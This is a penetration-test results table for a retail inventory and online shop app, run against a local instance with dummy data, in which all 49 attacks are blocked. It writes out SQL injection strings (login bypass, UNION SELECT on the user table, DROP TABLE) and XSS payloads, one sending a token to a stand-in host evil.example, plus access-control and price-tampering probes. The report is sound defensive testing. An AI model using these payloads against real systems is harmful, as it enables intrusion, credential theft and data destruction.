# RetailShield attack results

* Date: 2026-12-06 20:49:41
* Target: http://127.0.0.1:8000 (our own computer, dummy data)
* Tests: 49, blocked: 49, not blocked: 0

| Attack | Test | Expected | Got | Verdict |
|---|---|---|---|---|
| 1. Password guessing | Try 1: '123456' | 400 wrong password | 400 {"detail": "Wrong username/email or password."} | BLOCKED (safe) |
| 1. Password guessing | Try 2: 'password' | 400 wrong password | 400 {"detail": "Wrong username/email or password."} | BLOCKED (safe) |
| 1. Password guessing | Try 3: 'karachi123' | 400 wrong password | 400 {"detail": "Wrong username/email or password."} | BLOCKED (safe) |
| 1. Password guessing | Try 4: 'admin@123' | 400 wrong password | 400 {"detail": "Wrong username/email or password."} | BLOCKED (safe) |
| 1. Password guessing | Try 5: 'Pakistan@1' | 400 wrong password | 400 {"detail": "Wrong username/email or password."} | BLOCKED (safe) |
| 1. Password guessing | Try 6: 'qwerty' | 429 account locked | 429 {"detail": "Too many failed attempts. Try again in 15 minutes."} | BLOCKED (safe) |
| 1. Password guessing | Try 7: 'Demo@Shield2026'  <- the REAL password | 429 account locked | 429 {"detail": "Too many failed attempts. Try again in 15 minutes."} | BLOCKED (safe) |
| 1. Password guessing | Try 8: 'letmein' | 429 account locked | 429 {"detail": "Too many failed attempts. Try again in 15 minutes."} | BLOCKED (safe) |
| 2. SQL injection | Login bypass with username  ' OR '1'='1' -- | 400, not logged in | 400 {"detail": "Wrong username/email or password."} | BLOCKED (safe) |
| 2. SQL injection | Login bypass with username  admin' -- | 400, not logged in | 400 {"detail": "Wrong username/email or password."} | BLOCKED (safe) |
| 2. SQL injection | Login bypass with username  " OR ""=" | 400, not logged in | 400 {"detail": "Wrong username/email or password."} | BLOCKED (safe) |
| 2. SQL injection | Search  ' OR '1'='1 | 0 rows, own branch only | 200, 0 rows, other-branch rows: 0 | BLOCKED (safe) |
| 2. SQL injection | Search  ' OR 1=1 -- | 0 rows, own branch only | 200, 0 rows, other-branch rows: 0 | BLOCKED (safe) |
| 2. SQL injection | Search  %' OR branch_id<>0 -- | 0 rows, own branch only | 200, 0 rows, other-branch rows: 0 | BLOCKED (safe) |
| 2. SQL injection | Search  ' UNION SELECT username, password, 1, 1, 1, 1, 1 FROM auth_user -- | 0 rows, own branch only | 200, 0 rows, other-branch rows: 0 | BLOCKED (safe) |
| 2. SQL injection | Search  '; DROP TABLE inventory_product; -- | 0 rows, own branch only | 200, 0 rows, other-branch rows: 0 | BLOCKED (safe) |
| 2. SQL injection | Products table still there after DROP TABLE try | 24 products | 200, 24 products | BLOCKED (safe) |
| 3. XSS | Product name  <script>alert('hacked')</script> | 400 refused, nothing saved | 400 {"name": ["The characters < and > are not allowed."]} | BLOCKED (safe) |
| 3. XSS | Product name  <img src=x onerror=alert(document.cookie)> | 400 refused, nothing saved | 400 {"name": ["The characters < and > are not allowed."]} | BLOCKED (safe) |
| 3. XSS | Product name  <svg onload=fetch('http://evil.example/'+localStorage.token)> | 400 refused, nothing saved | 400 {"name": ["The characters < and > are not allowed."]} | BLOCKED (safe) |
| 3. XSS | Profile first name  <script>... | 400 refused | 400 {"first_name": ["The characters < and > are not allowed."]} | BLOCKED (safe) |
| 3. XSS | Content-Security-Policy header is sent | script-src 'self' | default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data:; frame-ances | BLOCKED (safe) |
| 4. Access control | Read products with NO login | 401 | 401 {"detail": "Authentication credentials were not provided."} | BLOCKED (safe) |
| 4. Access control | Read products with a FAKE token | 401 | 401 {"detail": "Invalid token."} | BLOCKED (safe) |
| 4. Access control | Guess product ids 1-67 to read other branches | 0 other-branch products | 0 other-branch products readable | BLOCKED (safe) |
| 4. Access control | Set stock=0 on product id 28 (not our branch) | 404 | 404 {"detail": "No Product matches the given query."} | BLOCKED (safe) |
| 4. Access control | Delete product id 28 (not our branch) | 403/404 | 404 {"detail": "No Product matches the given query."} | BLOCKED (safe) |
| 4. Access control | Sell product id 28 of another branch | 400 refused | 400 {"product": ["Product not found in your branch."]} | BLOCKED (safe) |
| 4. Access control | Buy Coca-Cola 1.5L for Rs 1 (fake unit_price) | server uses real price Rs 220.00 | 201, charged Rs 220.00 | BLOCKED (safe) |
| 4. Access control | List all users  (GET /api/users/) | 403 forbidden | 403 {"detail": "Only admins can manage users."} | BLOCKED (safe) |
| 4. Access control | Create myself a super admin  (POST /api/users/) | 403 forbidden | 403 {"detail": "Only admins can add users."} | BLOCKED (safe) |
| 4. Access control | Create a branch  (POST /api/branches/) | 403 forbidden | 403 {"detail": "Only Super Admin can add or change branches."} | BLOCKED (safe) |
| 4. Access control | Read the audit logs  (GET /api/audit-logs/) | 403 forbidden | 403 {"detail": "Only the Super Admin can view audit logs."} | BLOCKED (safe) |
| 4. Access control | List backups  (GET /api/backups/) | 403 forbidden | 403 {"detail": "Only Super Admin can manage backups."} | BLOCKED (safe) |
| 4. Access control | Make a backup  (POST /api/backups/create/) | 403 forbidden | 403 {"detail": "Only Super Admin can manage backups."} | BLOCKED (safe) |
| 4. Access control | Restore a backup (path trick)  (POST /api/backups/restore/) | 403 forbidden | 403 {"detail": "Only Super Admin can manage backups."} | BLOCKED (safe) |
| 4. Access control | Add a supplier  (POST /api/suppliers/) | 403 forbidden | 403 {"detail": "Only Super Admin can manage suppliers."} | BLOCKED (safe) |
| 6. Online shop | Customer opens staff API /api/products/ | 403 forbidden | 403 {"detail": "This page is for staff only."} | BLOCKED (safe) |
| 6. Online shop | Customer opens staff API /api/users/ | 403 forbidden | 403 {"detail": "This page is for staff only."} | BLOCKED (safe) |
| 6. Online shop | Customer opens staff API /api/orders/ | 403 forbidden | 403 {"detail": "This page is for staff only."} | BLOCKED (safe) |
| 6. Online shop | Customer opens staff API /api/payments/ | 403 forbidden | 403 {"detail": "This page is for staff only."} | BLOCKED (safe) |
| 6. Online shop | Customer opens staff API /api/reports/sales/ | 403 forbidden | 403 {"detail": "This page is for staff only."} | BLOCKED (safe) |
| 6. Online shop | Customer opens staff API /api/security/overview/ | 403 forbidden | 403 {"detail": "This page is for staff only."} | BLOCKED (safe) |
| 6. Online shop | Guess order ids 1-80 to read other customers' orders | 0 other orders (404) | 0 other orders readable [] | BLOCKED (safe) |
| 6. Online shop | Cancel order id 1 (someone else's) | 404 | 404 {"detail": "Order not found."} | BLOCKED (safe) |
| 6. Online shop | Buy Colgate Toothpaste 150g for Rs 1 (fake price and total) | server uses Rs 385.00 | 201, charged Rs 385.0 + delivery | BLOCKED (safe) |
| 6. Online shop | Add quantity -5 (to get money back) | 400 | 400 {"quantity": ["Quantity must be 1 to 50."]} | BLOCKED (safe) |
| 6. Online shop | Add quantity 100000 | 400 | 400 {"quantity": ["Quantity must be 1 to 50."]} | BLOCKED (safe) |
| 6. Online shop | Checkout to address id 1 (another customer's) | 400 refused | 400 {"address": ["Choose one of your delivery addresses."]} | BLOCKED (safe) |
